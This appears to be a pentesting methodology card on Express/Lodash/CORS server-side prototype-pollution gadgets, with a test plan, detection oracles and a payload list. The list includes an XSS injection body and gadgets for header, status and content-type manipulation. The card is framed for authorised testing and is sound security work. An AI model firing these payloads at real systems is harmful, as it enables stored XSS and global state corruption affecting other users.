# Express Prototype Pollution Gadgets

`pentesting-web/deserialization/nodejs-proto-prototype-pollution/express-prototype-pollution-gadgets.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/nodejs-proto-prototype-pollution/express-prototype-pollution-gadgets.md)

> Known server-side prototype-pollution gadgets in Express/Lodash/CORS that turn a __proto__ pollution primitive into reflected/stored XSS, header injection, status/method manipulation, and detection oracles.

## Fire when you see (fingerprints)
- Express app reflecting request JSON via res.send(obj)
- bodyParser.json({type:'application/json'}) in use
- Lodash _.merge({}, req.body) or similar recursive merge of user input
- response Content-Type flips from application/json to text/html
- CORS module installed (Access-Control-* headers present)
- JSON response spacing changes after sending __proto__ payload
- Node/Express stack (X-Powered-By: Express)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* Express/Node + a server-side PP primitive · *do:* confirm `X-Powered-By: Express`, a JSON endpoint that recursively merges user input (`_.merge({}, req.body)` shape) and reflects it via `res.send(obj)`, `bodyParser.json` in use · *expect:* JSON-echo endpoint + Node banner · *→* pass: P1 · fail: no Express-SSPP surface, stop.
- [P0.2] controlled/isolated target + controlled account; proxy on; baseline the JSON POST/response. floor: SSPP mutates process-global `Object.prototype` → state PERSISTS across requests, affects OTHER users, and a wrong gadget can crash the worker (DoS). Controlled target only; lead with the safe scanner gadgets; revert/restart after. Operator fires.

**P1 · Surface mapping**
- [P1.1] enumerate every endpoint that parses a JSON body and merges/clones it into an object (profile update, settings save, bulk import, config PUT) — one line per merge sink.
- [P1.2] note modules that unlock specific gadgets: CORS installed (`Access-Control-*` headers present), Lodash merge, body-parser `type` config.

**P2 · Detection probes (safe, non-breaking first)**
- [P2.1] *do:* send `{"__proto__":{"json spaces":" "}}` then a normal request (see Payloads) · *expect:* serialized JSON gains an extra space (`{"foo":  "bar"}`) = pollution reached the serializer · *→* pass: P3 · fail: P2.2. floor: safest signal, no behavior break.
- [P2.2] *do:* reflected-value oracle `{"unusualName":"value","__proto__":"test"}`; Lodash variant `{"__proto__":{"a":"value1"},"a":"value2","b":"value3"}` · *expect:* only `unusualName` reflected (proto dropped) = likely vulnerable; only `b` reflected = Lodash existence-check merge · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* error oracle — assign `({}).__proto__.__proto__ = {}` (object) vs `= "x"` (string) through the merge sink · *expect:* object form throws TypeError, string is a no-op = pollution occurred · *→* pass: P3 · fail: not polluting, stop.

**P3 · Confirmation**
- [P3.1] *do:* baseline (clean body) vs one polluted body differing ONLY by the `__proto__` key · *expect:* the delta (extra space / TypeError / dropped reflected attr) appears only with the proto key = real SSPP · *→* pass: P4.

**P4 · Exploitation ladder (gadget → impact)**
- [P4.1] *trigger:* `res.send(obj)` + JSON body-parser · *do:* `{"__proto__":{"_body":true,"body":"<script>…"}}` (see Payloads) · *expect:* response `Content-Type` flips JSON→`text/html` and reflects `_body` = stored/reflected XSS out of a JSON-only reflection · floor: benign `alert(document.domain)`; revert pollution immediately.
- [P4.2] *trigger:* CORS module present · *do:* `{"__proto__":{"exposedHeaders":["foo"]}}` · *expect:* response gains `Access-Control-Expose-Headers: foo` = header injection via PP.
- [P4.3] *do:* status/method gadgets — `{"__proto__":{"status":510}}` (status flips to 510); `{"__proto__":{"head":true}}` (OPTIONS allow list drops a verb, `POST,GET,HEAD`→`POST;GET`) · *expect:* the stated response change = control over status/method surface · floor: low-value alone, mutates global state for other users — capture then revert.

**P5 · Escalation & chaining**
- [P5.1] *do:* `{"__proto__":{"allowDots":true}}` to switch on Express query-string object creation (`?foo.bar=baz`) · *expect:* query params now build nested objects = a second PP sink to chain · ref Related `nodejs prototype pollution`, `CORS misconfiguration`, `XSS`. pivots: JSON→HTML gadget → XSS→ATO; `exposedHeaders` → CORS credential leak.
- [P5.2] *trigger:* an app/dep gadget reachable from the polluted prototype · *do:* hunt a dangerous sink (template render options, `child_process` options) only if a concrete gadget exists in deps · *expect:* code exec; honest severity = demonstrated only — most SSPP here tops out at XSS/oracle, do not claim RCE/DoS you did not (and must not) trigger.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: clean baseline + polluted request + the single `__proto__` variable + before/after response (header/status/body delta) + raw req/resp + screenshot. Run the 8-gate. Severity = demonstrated ceiling (stored XSS if JSON→HTML landed; else oracle-only = informational). State the persistence/other-user impact honestly.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control per gadget (e.g. "json-spaces confirmed PP; `_body/body` gadget blocked — Express patched") + evidence ref to this card's `## Live results` and engagement memory. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** two stages, each request differing from a clean baseline ONLY by the `__proto__` key — (1) **pollution proven**: a safe detector fires where baseline is clean — JSON-spaces (`{"__proto__":{"json spaces":" "}}` → an extra space in serialized output) or the error oracle (`({}).__proto__.__proto__={}` → TypeError vs `="x"` → no-op); (2) **gadget consumed**: a gadget turns the polluted prototype into an observable effect — for the XSS path a headless browser loads the response and a **benign DOM marker EXECUTES** in victim context (sentinel `window.__x`/`console.log` via the `_body`/`body` Content-Type-flip gadget), not merely that `<script>` appears in the body. Pollution that lands with NO reachable gadget = true-negative/refute, not a finding.
- **Success shapes:** detection oracles — JSON-spaces extra space, reflected-value drop (`{"unusualName":…,"__proto__":"test"}` → only `unusualName` reflected), Lodash existence-check (`…"a":"value1"…"a":"value2","b":"value3"` → only `b`), TypeError-vs-no-op. Impact gadgets, each its own effect — `_body`/`body` → `Content-Type: text/html` + reflected `<script>` → DOM-XSS; `exposedHeaders:["foo"]` → `Access-Control-Expose-Headers: foo` (needs CORS module); `head:true` → OPTIONS allow-list drops a verb (`POST,GET,HEAD` → `POST;GET`); `status:510` → status flips; `allowDots:true` → `?foo.bar=baz` query-object creation (chain sink). The UTF-7 content-type gadget is historical/version-dependent — modern browsers don't honor it, so its absence is not a negative for the `_body` path.
- **Benign proof (floor):** DOM marker (`window.__x`/`console.log`) only, never `alert/confirm/prompt`. SSPP mutates process-global `Object.prototype` — lead with the non-breaking JSON-spaces gadget, capture the one before/after delta, then REVERT the polluted prop immediately (state persists across requests and affects other users); controlled/isolated target only, operator-fired; never chase an RCE/DoS gadget you cannot safely trigger.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: High — stored/reflected DOM-XSS executing in a victim's context when the JSON→HTML gadget lands (chain to ATO); Medium — a CORS `exposedHeaders` / header / status-method gadget with a concrete effect but no script execution; Info — detection-oracle only (pollution proven, no reachable gadget). The global-mutation persistence/other-user impact is recorded in the precondition.
- **Fallback:** clean deterministic oracle (baseline-vs-single-`__proto__`-key delta + the gadget's observable effect; DOM marker for the XSS path).

**Dedup:** per-input · key = the merge sink (route-template of the JSON endpoint recursively merging user input) + the gadget it reaches — each source→gadget chain is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- JSON spaces gadget: send {"__proto__":{"json spaces":" "}} and watch for an extra space in serialized JSON output (safe, non-breaking scanner signal)
- Error oracle: ({}).__proto__.__proto__ = {} throws TypeError, = "x" is a no-op — use to confirm pollution occurred
- Reflected-value oracle: send {"unusualName":"value","__proto__":"test"}; if only the unusual attr is reflected, app is likely vulnerable
- Lodash existence-check oracle: {"__proto__":{"a":"value1"},"a":"value2","b":"value3"} — if only 'b' reflects, Lodash is verifying property existence before merge


## Exploitation
- Change JSON content-type to HTML: pollute _body and body so Express serves HTML and reflects _body, yielding stored XSS
- Historical UTF-7 content-type coercion via __proto__.content-type (version-dependent, modern browsers don't honor UTF-7)
- Header injection: __proto__.exposedHeaders=['foo'] forces Access-Control-Expose-Headers (needs CORS module)
- OPTIONS method hiding: __proto__.head=true removes a method from the OPTIONS allow response
- Status code control: __proto__.status=510
- allowDots gadget: __proto__.allowDots=true makes Express build objects from query string (?foo.bar=baz) to chain another PP vector


## Escalation
- JSON->HTML gadget converts a non-exploitable JSON reflection into stored XSS in victim browser context
- allowDots gadget provides a query-string object-creation sink to reach a second prototype-pollution vulnerability (chain primitive)


## Payloads
```
{ "__proto__": { "_body": true, "body": "<script>evil()" } }
{ "__proto__": { "content-type": "application/json; charset=utf-7" } }
{ "__proto__": { "json spaces": " " } }
{ "__proto__": { "exposedHeaders": ["foo"] } }
{"__proto__":{"head":true}}
{ "__proto__": { "status": 510 } }
{ "__proto__": { "allowDots": true } }
{"unusualName":"value","__proto__":"test"}
```


## Notes
- Gadgets are version/config dependent — Express version, body-parser config, and whether Lodash/CORS modules are present all matter
- Source: PortSwigger Server-Side Prototype Pollution research


## Related
- nodejs prototype pollution
- hunt-api-misconfig (prototype pollution)
- CORS misconfiguration
- XSS
